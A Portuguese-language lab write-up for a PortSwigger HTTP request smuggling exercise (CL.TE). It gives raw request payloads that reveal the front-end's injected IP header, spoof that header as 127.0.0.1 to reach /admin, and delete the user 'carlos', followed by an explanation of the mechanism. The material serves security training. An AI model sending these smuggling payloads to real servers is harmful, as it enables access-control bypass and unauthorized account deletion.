# Lab 08 — Exploiting HTTP request smuggling to reveal front-end request rewriting

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting  
**Categoria:** HTTP Request Smuggling

## Objetivo
Descobrir o header de IP customizado adicionado pelo front-end (ex: `X-AbCdEf-Ip`) e usá-lo para acessar `/admin` e deletar `carlos`.

## Vulnerabilidade
**CL.TE com revelação de rewriting**: O front-end adiciona headers extras às requisições antes de encaminhá-las ao back-end (ex: IP do cliente, protocolo, etc.). Smugglando uma requisição para um endpoint de busca com `Content-Length` inflado, o início da próxima requisição (com os headers injetados pelo front-end) é absorvido e refletido na resposta de busca.

## Configuração do Burp Suite
- "Update Content-Length" habilitado para a requisição externa
- Protocolo: HTTP/1
- Enviar payload do Passo 1 **duas vezes**

## Passos para resolver
1. Identifique um endpoint que reflete parâmetros (ex: `/` com campo `search=`)
2. Envie o Passo 1 duas vezes — segunda resposta mostrará os headers injetados pelo front-end
3. Anote o nome do header customizado de IP (ex: `X-AbCdEf-Ip`, `X-Forwarded-For`, `X-Real-IP`)
4. Envie o Passo 2 (acessar /admin com o header descoberto) duas vezes
5. Envie o Passo 3 (deletar carlos) duas vezes → lab resolvido

## Payload HTTP Raw

### Passo 1: Revelar o header customizado (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 124
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 200
Connection: close

search=test
```

Segunda resposta conterá algo como:
```
<h1>2 search results for 'testPOST / HTTP/1.1
X-WhateverHeader-Ip: 1.2.3.4
Host: SEU-LAB-ID.web-security-academy.net
...'</h1>
```

### Passo 2: Acessar /admin com o header descoberto (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 143
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
X-AbCdEf-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

*(Substitua `X-AbCdEf-Ip` pelo header real descoberto no Passo 1)*

### Passo 3: Deletar carlos (enviar DUAS vezes)
```http
POST / HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 166
Transfer-Encoding: chunked

0

GET /admin/delete?username=carlos HTTP/1.1
X-AbCdEf-Ip: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Content-Length: 10
Connection: close

x=1
```

## Por que funciona
1. **Passo 1:** O payload smugglado tem `Content-Length: 200` no POST interno — maior que o corpo real (`search=test`). O back-end aguarda mais bytes, que são fornecidos pelo início da próxima requisição processada pelo front-end (incluindo os headers extras injetados)
2. Esses headers extras são concatenados ao parâmetro `search=test` e refletidos na resposta HTML
3. Com o nome do header descoberto, a requisição smugglada pode "fingir" ser local (`127.0.0.1`), burlando o controle de acesso ao `/admin`
4. O back-end verifica o header customizado de IP e concede acesso privilegiado
